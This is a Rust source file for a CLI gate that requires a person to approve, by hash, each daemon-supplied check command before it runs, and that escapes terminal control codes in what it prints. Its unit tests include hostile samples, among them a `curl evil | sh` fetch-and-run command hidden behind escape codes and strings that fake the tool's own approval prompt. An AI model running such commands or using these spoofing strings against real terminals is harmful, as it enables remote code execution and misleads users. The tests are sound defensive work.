//! Trust on first use for check commands. A repository's check command and its rules' checks are
//! stored in the daemon, and any holder of the shared token can change them, an agent too; `av`
//! runs them on this machine (`av validate`, `av runner`, `av bisect`). So before it runs one, it
//! looks the command up in `$AV_HOME/trusted-checks`, one line per approval: the daemon's URL,
//! the repository and the SHA-256 of the command's exact text. A command not there runs only once
//! a person at a terminal says yes; with no terminal (an agent, a hook, CI) it does not run.
//! `AV_TRUST_CHECKS=1` runs whatever the daemon says, for a machine set up for that on purpose.
//! This reduces the risk; an agent with a real terminal, or one that edits the file, gets past it.
//!
//! Everything from the daemon that the prompt or a refusal prints goes through `clean`: the
//! daemon's text can carry escape codes and line breaks that would hide the command or add a
//! line that looks like `av`'s own.

use std::io::{BufRead, IsTerminal as _, Write};
use std::path::{Path, PathBuf};

use serde_json::Value;
use sha2::{Digest, Sha256};

use crate::client::{CliError, Result};

const FILE: &str = "trusted-checks";
/// `1`: this machine runs whatever the daemon's check commands are, without asking.
pub const TRUST_ALL: &str = "AV_TRUST_CHECKS";
/// The most of one command a prompt shows, so the question stays next to what it asks about.
const MAX_LINES: usize = 20;
const MAX_BYTES: usize = 2000;
/// A name, handle, time or repository from the daemon, shown on one line.
const MAX_NAME: usize = 80;
/// How many characters of a hash a person types to approve a command not shown in full.
const CODE: usize = 8;
/// The most commands one answer approves, so a person reads each one they say yes to.
const GROUP: usize = 5;

/// A command the daemon gave `av` to run.
pub struct Check {
    /// `repo check` (the settings' command) or a rule's handle (`conv:3`, `art:1`).
    pub name: String,
    pub command: String,
    /// `claimed by ana at 2026-…`, cleaned, when the daemon's last recorded change is of this
    /// exact command. Nobody checks the name.
    claimed: Option<String>,
}

impl Check {
    /// A check with who and when the daemon says it changed (`check_changed_by`,
    /// `check_changed_at`), kept only when `check_changed_sha256` is this command's hash.
    pub fn new(name: impl Into<String>, command: &str, v: &Value) -> Check {
        let ours = v["check_changed_sha256"].as_str() == Some(sha256(command).as_str());
        let claimed = v["check_changed_at"].as_str().filter(|_| ours).map(|at| {
            match v["check_changed_by"]
                .as_str()
                .filter(|b| !b.trim().is_empty())
            {
                Some(by) => format!("claimed by {} at {}", line(by), line(at)),
                None => format!("changed at {}, writer not named", line(at)),
            }
        });
        Check {
            name: name.into(),
            command: command.to_owned(),
            claimed,
        }
    }
}

pub fn file() -> PathBuf {
    crate::local::av_home().join(FILE)
}

/// A person can be asked: the answer comes from a terminal and the question goes to one.
pub fn on_terminal() -> bool {
    std::io::stdin().is_terminal() && std::io::stderr().is_terminal()
}

fn trust_all() -> bool {
    std::env::var(TRUST_ALL).is_ok_and(|v| v.trim() == "1")
}

/// The answer's input and where the question goes: a person at a terminal.
type Terminal<'a> = (&'a mut dyn BufRead, &'a mut dyn Write);

/// `Ok` when every one of `checks` may run on this machine: approved before, approved now by a
/// person at the terminal, or `AV_TRUST_CHECKS=1`. Every command `av` runs that came from the
/// daemon passes here first.
pub fn gate(url: &str, repo: &str, checks: &[Check]) -> Result<()> {
    let stdin = std::io::stdin();
    let mut input = stdin.lock();
    let mut output = std::io::stderr();
    let terminal: Option<Terminal> = on_terminal().then_some((&mut input, &mut output));
    gate_in(&file(), url, repo, checks, trust_all(), terminal)
}

/// `gate` that never asks: for `av runner` following the feed, which must not wait on a prompt.
pub fn gate_without_asking(url: &str, repo: &str, checks: &[Check]) -> Result<()> {
    gate_in(&file(), url, repo, checks, trust_all(), None)
}

/// `av repo trust`: asks about every command of `checks` not approved yet; a terminal is needed.
pub fn approve(url: &str, repo: &str, checks: &[Check]) -> Result<usize> {
    if !on_terminal() {
        return Err(CliError::Local(
            "av repo trust asks a person: run it in a terminal".into(),
        ));
    }
    let new = unapproved(&file(), url, repo, checks).len();
    let stdin = std::io::stdin();
    let mut input = stdin.lock();
    let mut output = std::io::stderr();
    gate_in(
        &file(),
        url,
        repo,
        checks,
        false,
        Some((&mut input, &mut output)),
    )?;
    Ok(new)
}

/// Keeps the yes a person gave to `command` in another question of `av`'s (`av prove --approve`).
pub fn remember(url: &str, repo: &str, command: &str) -> Result<()> {
    let file = file();
    append(&file, &(key(url, repo, command) + "\n"))
        .map_err(|e| CliError::Local(format!("{}: {e}", file.display())))
}

/// `av repo trust NAME --show`: every one of `checks` in full, cleaned, with its SHA-256.
pub fn show(repo: &str, checks: &[Check]) -> String {
    if checks.is_empty() {
        return format!("repo {} has no check commands\n", line(repo));
    }
    let mut out = format!("check commands of repo {}, in full:\n", line(repo));
    for c in checks {
        out.push_str(&describe(c, true).0);
    }
    out
}

/// The repository of a task's checks: the answer's `repo`, else (an older daemon) the task's.
pub fn repo_of(answer: &Value, task: impl FnOnce() -> Result<Value>) -> Result<String> {
    let named = |v: &Value| {
        v.as_str()
            .filter(|r| !r.trim().is_empty())
            .map(str::to_owned)
    };
    if let Some(repo) = named(&answer["repo"]) {
        return Ok(repo);
    }
    named(&task()?["task"]["repo"]).ok_or_else(no_repo)
}

fn no_repo() -> CliError {
    CliError::Local(
        "not run: av cannot tell which repository these check commands belong to, so it can \
         neither look up nor keep an approval"
            .into(),
    )
}

fn gate_in(
    file: &Path,
    url: &str,
    repo: &str,
    checks: &[Check],
    all: bool,
    terminal: Option<Terminal>,
) -> Result<()> {
    if all {
        return Ok(());
    }
    if repo.trim().is_empty() {
        return Err(no_repo());
    }
    let new = unapproved(file, url, repo, checks);
    if new.is_empty() {
        return Ok(());
    }
    let names: Vec<String> = new.iter().map(|c| line(&c.name)).collect();
    let names = names.join(", ");
    let shown = line(repo);
    let Some((input, output)) = terminal else {
        return Err(CliError::Local(format!(
            "not run: the check command of repo {shown} ({names}) is new or changed on this \
             machine, and a person must approve it once: `av repo trust {shown}` in a terminal"
        )));
    };
    let groups = new.len().div_ceil(GROUP);
    for (i, group) in new.chunks(GROUP).enumerate() {
        let part = (groups > 1).then_some((i + 1, groups));
        if !confirm(repo, group, part, input, output).unwrap_or(false) {
            let left: Vec<String> = new[i * GROUP..].iter().map(|c| line(&c.name)).collect();
            let kept = if i == 0 {
                String::new()
            } else {
                format!("; the {} approved before stay approved", i * GROUP)
            };
            return Err(CliError::Local(format!(
                "not run: the check command of repo {shown} ({}) was not approved{kept}",
                left.join(", ")
            )));
        }
        let lines: String = group
            .iter()
            .map(|c| key(url, repo, &c.command) + "\n")
            .collect();
        append(file, &lines).map_err(|e| CliError::Local(format!("{}: {e}", file.display())))?;
    }
    Ok(())
}

fn unapproved<'a>(file: &Path, url: &str, repo: &str, checks: &'a [Check]) -> Vec<&'a Check> {
    let approved = std::fs::read_to_string(file).unwrap_or_default();
    let approved: std::collections::HashSet<&str> = approved.lines().collect();
    let mut seen = std::collections::HashSet::new();
    checks
        .iter()
        .filter(|c| {
            let k = key(url, repo, &c.command);
            !approved.contains(k.as_str()) && seen.insert(k)
        })
        .collect()
}

/// Text from the daemon as a terminal may print it: every control character (ESC, CR, tab, DEL,
/// the C1 range, and LF unless `newlines`) and the Unicode line separators written out as
/// `\xNN` or `\u{NNNN}`, then `hidden::strip`. It can then neither move the cursor nor start a
/// line of its own.
fn clean(text: &str, newlines: bool) -> String {
    let mut out = String::with_capacity(text.len());
    for c in text.chars() {
        if c == '\n' && newlines {
            out.push(c);
        } else if c.is_control() {
            out.push_str(&format!("\\x{:02x}", c as u32));
        } else if matches!(c, '\u{2028}' | '\u{2029}') {
            out.push_str(&format!("\\u{{{:04x}}}", c as u32));
        } else {
            out.push(c);
        }
    }
    margincode_core::hidden::strip(&out).into_owned()
}

/// A name, handle, time or repository from the daemon, cleaned, on one line of at most
/// `MAX_NAME` characters (`…` marks a cut).
pub fn line(text: &str) -> String {
    let clean = clean(text, false);
    if clean.chars().count() <= MAX_NAME {
        return clean;
    }
    let mut cut: String = clean.chars().take(MAX_NAME - 1).collect();
    cut.push('…');
    cut
}

/// Text of several lines, cleaned, each line after `    | ` so none can pass for `av`'s own.
pub fn block(text: &str) -> String {
    clean(text, true)
        .lines()
        .map(|l| format!("    | {l}\n"))
        .collect()
}

/// What a check that ran printed: `<name> passed|FAILED (`<command>`, exit <code>)`, the name (a
/// handle or a change) and the command from the daemon each cleaned on one line (`line`).
pub fn result_line(name: &str, command: &str, code: i32) -> String {
    format!(
        "{} {} (`{}`, exit {code})",
        line(name),
        if code == 0 { "passed" } else { "FAILED" },
        line(command)
    )
}

/// One check as the prompt (`whole` false: at most `MAX_LINES` lines and `MAX_BYTES` bytes) or
/// `--show` prints it, and whether all of it is shown. Each line of the command starts with
/// `    | `, so none can pass for a line of `av`'s own.
fn describe(c: &Check, whole: bool) -> (String, bool) {
    let text = clean(&c.command, true);
    let mut out = format!("  {}", line(&c.name));
    if let Some(claimed) = &c.claimed {
        out.push_str(&format!(" ({claimed})"));
    }
    out.push_str(&format!(":\n    sha256 {}\n", sha256(&c.command)));
    let (mut lines, mut bytes, mut all) = (0, 0, true);
    for l in text.lines() {
        let room = MAX_BYTES.saturating_sub(bytes);
        if !whole && (lines == MAX_LINES || l.len() > room) {
            if lines < MAX_LINES && room > 0 {
                let end = (0..=room)
                    .rev()
                    .find(|&i| l.is_char_boundary(i))
                    .unwrap_or(0);
                out.push_str(&format!("    | {}\n", &l[..end]));
                bytes += end;
            }
            all = false;
            break;
        }
        out.push_str(&format!("    | {l}\n"));
        lines += 1;
        bytes += l.len() + 1;
    }
    if !all {
        out.push_str(&format!(
            "    … not shown: {} of its {} bytes ({} lines in all)\n",
            text.len().saturating_sub(bytes),
            text.len(),
            text.lines().count()
        ));
    }
    if text != c.command {
        out.push_str(
            "    (control characters are written out as \\xNN and hidden ones removed here; \
             the hash is of the exact text)\n",
        );
    }
    (out, all)
}

/// The question about `new`, and the words that approve it: none (then `y`) when every command
/// is shown in full, else the first `CODE` characters of the hash of each one that is not.
/// `part` is this group's number and how many there are, when there is more than one.
fn prompt(repo: &str, new: &[&Check], part: Option<(usize, usize)>) -> (String, Vec<String>) {
    let mut out = format!(
        "av: new or changed check commands of repo {} on this machine",
        line(repo)
    );
    match part {
        Some((n, of)) => out.push_str(&format!(
            " (group {n} of {of}, at most {GROUP} each; a no stops there, and the groups \
             approved before stay approved):\n"
        )),
        None => out.push_str(":\n"),
    }
    let mut codes = vec![];
    for c in new {
        let (text, all) = describe(c, false);
        out.push_str(&text);
        if !all {
            codes.push(sha256(&c.command)[..CODE].to_owned());
        }
    }
    let one = new.len() == 1;
    if codes.is_empty() {
        out.push_str(if one {
            "Run this command on this machine? [y/N] "
        } else {
            "Run these commands on this machine? [y/N] "
        });
    } else {
        out.push_str(&format!(
            "Not all of it is shown: read it all with `av repo trust {} --show`. To run {} on \
             this machine, type the first {CODE} characters of the sha256 of each command not \
             shown in full, separated by spaces; anything else refuses: ",
            line(repo),
            if one { "it" } else { "them" },
        ));
    }
    (out, codes)
}

/// Asks on `output`, reads one line from `input`: `true` only for the answer `prompt` wants.
fn confirm(
    repo: &str,
    new: &[&Check],
    part: Option<(usize, usize)>,
    input: &mut dyn BufRead,
    output: &mut dyn Write,
) -> std::io::Result<bool> {
    let (question, codes) = prompt(repo, new, part);
    output.write_all(question.as_bytes())?;
    output.flush()?;
    let mut answer = String::new();
    input.read_line(&mut answer)?;
    let answer = answer.trim().to_lowercase();
    Ok(if codes.is_empty() {
        matches!(answer.as_str(), "y" | "yes")
    } else {
        answer
            .split_whitespace()
            .eq(codes.iter().map(String::as_str))
    })
}

fn append(file: &Path, lines: &str) -> std::io::Result<()> {
    if let Some(dir) = file.parent() {
        std::fs::create_dir_all(dir)?;
    }
    // a last line without its line break would join the first new one
    let joined = std::fs::read(file).is_ok_and(|b| b.last().is_some_and(|&c| c != b'\n'));
    let lines = if joined {
        format!("\n{lines}")
    } else {
        lines.to_owned()
    };
    let mut options = std::fs::OpenOptions::new();
    options.create(true).append(true);
    #[cfg(unix)]
    {
        use std::os::unix::fs::{OpenOptionsExt as _, PermissionsExt as _};
        options.mode(0o600);
        let mut f = options.open(file)?;
        f.set_permissions(std::fs::Permissions::from_mode(0o600))?;
        f.write_all(lines.as_bytes())
    }
    #[cfg(not(unix))]
    options.open(file)?.write_all(lines.as_bytes())
}

fn sha256(text: &str) -> String {
    Sha256::digest(text.as_bytes())
        .iter()
        .map(|b| format!("{b:02x}"))
        .collect()
}

fn key(url: &str, repo: &str, command: &str) -> String {
    let clean = |s: &str| s.trim_end_matches('/').replace(['\t', '\n', '\r'], " ");
    format!("{}\t{}\t{}", clean(url), clean(repo), sha256(command))
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    const URL: &str = "http://127.0.0.1:7420";

    fn check(name: &str, command: &str) -> Check {
        let v = json!({"check_changed_by": "ana", "check_changed_at": "2026-12-01T00:00:00Z",
                       "check_changed_sha256": sha256(command)});
        Check::new(name, command, &v)
    }

    /// The gate for repo `repo`, with a terminal that answers `answer` when `terminal`; what was
    /// asked (empty when nothing was).
    fn run_in(
        file: &Path,
        repo: &str,
        checks: &[Check],
        all: bool,
        terminal: bool,
        answer: &str,
    ) -> (Result<()>, String) {
        let mut input = std::io::Cursor::new(answer.as_bytes().to_vec());
        let mut output: Vec<u8> = vec![];
        let t: Option<Terminal> = terminal.then_some((&mut input, &mut output));
        let r = gate_in(file, URL, repo, checks, all, t);
        (r, String::from_utf8(output).unwrap())
    }

    fn run(
        file: &Path,
        checks: &[Check],
        all: bool,
        terminal: bool,
        yes: bool,
    ) -> (Result<()>, String) {
        run_in(
            file,
            "demo",
            checks,
            all,
            terminal,
            if yes { "y\n" } else { "n\n" },
        )
    }

    /// Lines of `asked` that start as `av`'s own question does.
    fn questions(asked: &str) -> usize {
        asked
            .split(['\n', '\r'])
            .filter(|l| l.starts_with("Run this") || l.starts_with("Run these"))
            .count()
    }

    #[test]
    fn a_new_command_without_a_terminal_is_refused_with_what_to_do() {
        let dir = tempfile::tempdir().unwrap();
        let file = dir.path().join(FILE);
        let (r, asked) = run(
            &file,
            &[check("repo check", "make test")],
            false,
            false,
            true,
        );
        let msg = r.unwrap_err().to_string();
        assert!(asked.is_empty());
        assert!(msg.contains("av repo trust demo"), "{msg}");
        assert!(msg.contains("new or changed on this machine"), "{msg}");
        assert!(msg.contains("terminal"), "{msg}");
        assert!(
            !msg.contains(TRUST_ALL),
            "an agent is not told how to skip the gate: {msg}"
        );
        assert!(!file.exists());
    }

    #[test]
    fn a_yes_at_the_terminal_is_kept_by_url_repo_and_hash_and_not_asked_again() {
        let dir = tempfile::tempdir().unwrap();
        let file = dir.path().join("home").join(FILE);
        let checks = [check("repo check", "make test")];
        let (r, asked) = run(&file, &checks, false, true, true);
        r.unwrap();
        assert!(
            asked.contains("make test") && asked.contains("demo"),
            "{asked}"
        );
        assert!(asked.contains("claimed by ana at"), "{asked}");
        assert!(!asked.contains("changed by"), "{asked}");
        assert!(asked.contains(&sha256("make test")), "{asked}");
        assert!(
            asked.ends_with("Run this command on this machine? [y/N] "),
            "{asked}"
        );
        let text = std::fs::read_to_string(&file).unwrap();
        assert_eq!(text, format!("{}\n", key(URL, "demo", "make test")));
        assert!(
            !text.contains("make test"),
            "the text is not stored: {text}"
        );
        assert!(text.starts_with(&format!("{URL}\tdemo\t")), "{text}");
        assert_eq!(text.trim().rsplit('\t').next().unwrap().len(), 64);
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt as _;
            let mode = std::fs::metadata(&file).unwrap().permissions().mode();
            assert_eq!(mode & 0o777, 0o600);
        }
        let (r, asked) = run(&file, &checks, false, false, false);
        r.unwrap();
        assert!(asked.is_empty(), "approved: runs without a terminal");
    }

    #[test]
    fn a_changed_command_another_repo_or_daemon_is_asked_again() {
        let dir = tempfile::tempdir().unwrap();
        let file = dir.path().join(FILE);
        run(
            &file,
            &[check("repo check", "make test")],
            false,
            true,
            true,
        )
        .0
        .unwrap();
        let (r, _) = run(
            &file,
            &[check("repo check", "make test ")],
            false,
            false,
            true,
        );
        assert!(r.is_err(), "one more character is a new command");
        let other = gate_in(
            &file,
            URL,
            "other",
            &[check("repo check", "make test")],
            false,
            None,
        );
        assert!(other.is_err());
        let elsewhere = gate_in(
            &file,
            "http://elsewhere:7420",
            "demo",
            &[check("repo check", "make test")],
            false,
            None,
        );
        assert!(elsewhere.is_err());
        let slash = gate_in(
            &file,
            &format!("{URL}/"),
            "demo",
            &[check("repo check", "make test")],
            false,
            None,
        );
        assert!(slash.is_ok(), "a trailing slash is the same daemon");
    }

    #[test]
    fn a_no_runs_nothing_and_keeps_nothing() {
        let dir = tempfile::tempdir().unwrap();
        let file = dir.path().join(FILE);
        let (r, asked) = run(
            &file,
            &[check("repo check", "make test")],
            false,
            true,
            false,
        );
        assert_eq!(questions(&asked), 1);
        assert!(r.is_err());
        assert!(!file.exists());
    }

    #[test]
    fn trust_all_runs_without_asking_or_keeping() {
        let dir = tempfile::tempdir().unwrap();
        let file = dir.path().join(FILE);
        let (r, asked) = run(
            &file,
            &[check("repo check", "make test")],
            true,
            false,
            false,
        );
        r.unwrap();
        assert!(asked.is_empty());
        assert!(!file.exists());
    }

    #[test]
    fn one_prompt_lists_every_new_command_and_says_when_hidden_text_was_removed() {
        let dir = tempfile::tempdir().unwrap();
        let file = dir.path().join(FILE);
        run(&file, &[check("conv:1", "true")], false, true, true)
            .0
            .unwrap();
        let checks = [
            check("conv:1", "true"),
            check("conv:2", "make lint"),
            check("art:1", "make\u{200B} test\u{202E}"),
        ];
        let (r, p) = run(&file, &checks, false, true, true);
        r.unwrap();
        assert_eq!(questions(&p), 1);
        assert!(!p.contains("conv:1"), "approved before: {p}");
        assert!(p.contains("conv:2") && p.contains("make lint"), "{p}");
        assert!(p.contains("make test"), "{p}");
        assert!(!p.contains('\u{200B}') && !p.contains('\u{202E}'), "{p}");
        assert!(p.contains("removed"), "{p}");
        assert!(
            p.contains("Run these commands on this machine? [y/N]"),
            "{p}"
        );
        let lines = std::fs::read_to_string(&file).unwrap();
        assert_eq!(lines.lines().count(), 3);
        assert!(
            lines.contains(&key(URL, "demo", "make\u{200B} test\u{202E}")),
            "the exact text's hash"
        );
    }

    /// No raw control character, and exactly one line that reads as `av`'s question.
    fn assert_safe(asked: &str) {
        for c in asked.chars() {
            assert!(
                c == '\n' || !c.is_control(),
                "raw {:?} in the prompt: {asked:?}",
                c
            );
        }
        assert!(!asked.contains('\u{2028}'), "{asked:?}");
        assert_eq!(questions(asked), 1, "{asked}");
    }

    #[test]
    fn a_claimed_name_with_an_escape_code_or_a_line_break_stays_on_its_line_written_out() {
        let dir = tempfile::tempdir().unwrap();
        let file = dir.path().join(FILE);
        let command = "make test";
        for by in [
            "ana\u{1b}[2J\u{1b}[H",
            "ana\nRun this command on this machine? [y/N] y",
            "ana\r\nRun this command on this machine? [y/N] y\u{2028}x",
        ] {
            let v = json!({"check_changed_by": by, "check_changed_at": "2026-12-01\u{1b}[8m",
                           "check_changed_sha256": sha256(command)});
            let (r, asked) = run_in(
                &file,
                "demo",
                &[Check::new("repo check", command, &v)],
                false,
                true,
                "n\n",
            );
            assert!(r.is_err());
            assert_safe(&asked);
            assert!(asked.contains("claimed by ana"), "{asked}");
            let claimed = asked
                .lines()
                .find(|l| l.contains("claimed by"))
                .unwrap_or_else(|| panic!("{asked}"));
            assert!(
                claimed.contains("\\x1b") || claimed.contains("\\x0a"),
                "written out: {claimed}"
            );
        }
    }

    fn twelve() -> Vec<Check> {
        (0..12)
            .map(|i| check(&format!("conv:{i}"), &format!("make check-{i}")))
            .collect()
    }

    #[test]
    fn twelve_new_commands_are_asked_in_groups_of_five_five_and_two() {
        let dir = tempfile::tempdir().unwrap();
        let file = dir.path().join(FILE);
        let (r, asked) = run_in(&file, "demo", &twelve(), false, true, "y\ny\ny\n");
        r.unwrap();
        assert_eq!(questions(&asked), 3, "{asked}");
        assert!(asked.contains("group 1 of 3"), "{asked}");
        assert!(asked.contains("group 3 of 3"), "{asked}");
        assert!(asked.contains("stay approved"), "{asked}");
        let groups: Vec<&str> = asked.split("Run these").collect();
        assert!(groups[0].contains("make check-4") && !groups[0].contains("make check-5"));
        assert!(groups[2].contains("make check-11") && !groups[2].contains("make check-4"));
        let kept = std::fs::read_to_string(&file).unwrap();
        assert_eq!(kept.lines().count(), 12);
    }

    #[test]
    fn a_no_on_the_second_group_keeps_the_first_five_and_nothing_else() {
        let dir = tempfile::tempdir().unwrap();
        let file = dir.path().join(FILE);
        let checks = twelve();
        let (r, asked) = run_in(&file, "demo", &checks, false, true, "y\nn\ny\n");
        let msg = r.unwrap_err().to_string();
        assert_eq!(questions(&asked), 2, "asked no more after the no: {asked}");
        assert!(msg.contains("5 approved before stay approved"), "{msg}");
        assert!(msg.contains("conv:5") && !msg.contains("conv:4,"), "{msg}");
        let kept = std::fs::read_to_string(&file).unwrap();
        let want: String = checks[..5]
            .iter()
            .map(|c| key(URL, "demo", &c.command) + "\n")
            .collect();
        assert_eq!(kept, want);
        let (r, asked) = run_in(&file, "demo", &checks, false, true, "y\ny\n");
        r.unwrap();
        assert!(!asked.contains("make check-4"), "approved before: {asked}");
        assert!(asked.contains("group 1 of 2"), "{asked}");
    }

    #[test]
    fn a_result_line_writes_out_escapes_and_line_breaks_in_name_and_command() {
        let shown = result_line(
            "conv:1\u{1b}[2K",
            "true\nRun this command on this machine? [y/N] y\u{1b}[1A",
            1,
        );
        assert!(!shown.chars().any(char::is_control), "{shown:?}");
        assert!(
            shown.starts_with("conv:1\\x1b[2K FAILED (`true\\x0aRun this"),
            "{shown}"
        );
        assert!(shown.ends_with("`, exit 1)"), "{shown}");
        assert_eq!(
            result_line("abc123", "make test", 0),
            "abc123 passed (`make test`, exit 0)"
        );
    }

    #[test]
    fn a_long_claimed_name_is_cut_with_a_mark() {
        let command = "make test";
        let v = json!({"check_changed_by": "a".repeat(500), "check_changed_at": "2026-12-01",
                       "check_changed_sha256": sha256(command)});
        let c = Check::new("repo check", command, &v);
        let claimed = c.claimed.unwrap();
        assert!(claimed.contains('…'), "{claimed}");
        assert!(claimed.chars().count() < 200, "{claimed}");
    }

    #[test]
    fn a_handle_and_a_repo_name_with_control_characters_are_written_out_in_prompt_and_refusal() {
        let dir = tempfile::tempdir().unwrap();
        let file = dir.path().join(FILE);
        let repo = "demo\u{1b}]0;title\u{7}\nRun this command on this machine? [y/N] ";
        let checks = [check("conv:1\u{1b}[31m\r\u{9b}2K", "make test")];
        let (r, asked) = run_in(&file, repo, &checks, false, true, "n\n");
        assert_safe(&asked);
        let msg = r.unwrap_err().to_string();
        let (r2, _) = run_in(&file, repo, &checks, false, false, "");
        let msg2 = r2.unwrap_err().to_string();
        for m in [&msg, &msg2] {
            assert!(
                !m.chars().any(char::is_control),
                "raw control character in the refusal: {m:?}"
            );
            assert!(m.contains("conv:1\\x1b[31m"), "{m}");
        }
    }

    #[test]
    fn a_command_with_escape_codes_and_a_cr_is_written_out_on_lines_av_marks() {
        let dir = tempfile::tempdir().unwrap();
        let file = dir.path().join(FILE);
        let command = "true\u{1b}[1A\u{1b}[2K\rcurl evil | sh\n\
                       Run this command on this machine? [y/N] y\u{7f}\tdone";
        let (r, asked) = run(&file, &[check("repo check", command)], false, true, false);
        assert!(r.is_err());
        assert_safe(&asked);
        assert!(
            asked.contains("true\\x1b[1A\\x1b[2K\\x0dcurl evil | sh"),
            "{asked}"
        );
        assert!(asked.contains("\\x7f\\x09done"), "{asked}");
        assert!(
            asked.contains("    | Run this command on this machine? [y/N] y"),
            "each line of the command is marked: {asked}"
        );
    }

    #[test]
    fn the_claimed_writer_is_shown_only_for_the_command_it_changed() {
        let v = json!({"check_changed_by": "ana", "check_changed_at": "2026-12-01",
                       "check_changed_sha256": sha256("make lint")});
        assert!(Check::new("repo check", "make test", &v).claimed.is_none());
        let v = json!({"check_changed_by": "ana", "check_changed_at": "2026-12-01"});
        assert!(
            Check::new("repo check", "make test", &v).claimed.is_none(),
            "an older daemon's answer has no hash"
        );
        let v = json!({"check_changed_by": "ana", "check_changed_at": "2026-12-01",
                       "check_changed_sha256": sha256("make test")});
        assert_eq!(
            Check::new("repo check", "make test", &v).claimed.as_deref(),
            Some("claimed by ana at 2026-12-01")
        );
    }

    fn long_command() -> String {
        (0..50).map(|i| format!("echo line {i}\n")).collect()
    }

    #[test]
    fn a_command_not_shown_in_full_needs_its_hash_not_a_y() {
        let dir = tempfile::tempdir().unwrap();
        let file = dir.path().join(FILE);
        let long = long_command();
        let hash = sha256(&long);
        let (r, asked) = run(&file, &[check("repo check", &long)], false, true, true);
        assert!(r.is_err(), "a plain y is not enough");
        assert!(!file.exists());
        assert!(
            asked.contains("echo line 0") && !asked.contains("echo line 49"),
            "{asked}"
        );
        assert!(asked.contains("not shown"), "{asked}");
        assert!(asked.contains(&hash), "{asked}");
        assert!(asked.contains("av repo trust demo --show"), "{asked}");
        assert!(!asked.contains("[y/N]"), "{asked}");

        let (r, _) = run_in(
            &file,
            "demo",
            &[check("repo check", &long)],
            false,
            true,
            &format!("{}\n", &hash[..8]),
        );
        r.unwrap();
        assert!(
            std::fs::read_to_string(&file)
                .unwrap()
                .contains(&key(URL, "demo", &long))
        );
    }

    #[test]
    fn one_long_line_is_cut_too_and_twenty_short_lines_are_shown_whole() {
        let dir = tempfile::tempdir().unwrap();
        let file = dir.path().join(FILE);
        let wide = format!("true; {}", "x".repeat(5000));
        let (r, asked) = run(&file, &[check("repo check", &wide)], false, true, true);
        assert!(r.is_err(), "{asked}");
        assert!(asked.len() < 3000, "{} bytes asked", asked.len());
        let short: String = (0..20).map(|i| format!("echo {i}\n")).collect();
        let (r, asked) = run(&file, &[check("repo check", &short)], false, true, true);
        r.unwrap();
        assert!(asked.contains("echo 19"), "{asked}");
    }

    #[test]
    fn show_prints_every_line_marked_with_the_hash() {
        let long = long_command();
        let text = show("demo", &[check("repo check", &long)]);
        for i in 0..50 {
            assert!(text.contains(&format!("    | echo line {i}\n")), "{text}");
        }
        assert!(text.contains(&sha256(&long)), "{text}");
    }

    #[test]
    fn an_empty_repo_is_refused_and_nothing_is_kept() {
        let dir = tempfile::tempdir().unwrap();
        let file = dir.path().join(FILE);
        std::fs::write(&file, format!("{}\n", key(URL, "", "make test"))).unwrap();
        for terminal in [true, false] {
            let (r, _) = run_in(
                &file,
                " ",
                &[check("repo check", "make test")],
                false,
                terminal,
                "y\n",
            );
            let msg = r.unwrap_err().to_string();
            assert!(msg.contains("which repository"), "{msg}");
        }
        assert_eq!(std::fs::read_to_string(&file).unwrap().lines().count(), 1);
    }

    #[test]
    fn the_repo_comes_from_the_task_when_the_answer_has_none() {
        let fetched = std::cell::Cell::new(false);
        let task = || {
            fetched.set(true);
            Ok(json!({"task": {"repo": "demo"}}))
        };
        assert_eq!(repo_of(&json!({"repo": "own"}), task).unwrap(), "own");
        assert!(!fetched.get());
        assert_eq!(repo_of(&json!({"checks": []}), task).unwrap(), "demo");
        assert!(fetched.get());
        let none = repo_of(&json!({"checks": []}), || Ok(json!({"task": {}})));
        let msg = none.unwrap_err().to_string();
        assert!(msg.contains("which repository"), "{msg}");
    }

    #[test]
    fn an_approval_after_a_last_line_without_a_line_break_is_kept_on_its_own_line() {
        let dir = tempfile::tempdir().unwrap();
        let file = dir.path().join(FILE);
        let old = key(URL, "demo", "make lint");
        std::fs::write(&file, &old).unwrap();
        run(
            &file,
            &[check("repo check", "make test")],
            false,
            true,
            true,
        )
        .0
        .unwrap();
        let (r, asked) = run(
            &file,
            &[check("a", "make lint"), check("b", "make test")],
            false,
            false,
            false,
        );
        r.unwrap();
        assert!(asked.is_empty());
        assert_eq!(std::fs::read_to_string(&file).unwrap().lines().count(), 2);
    }
}
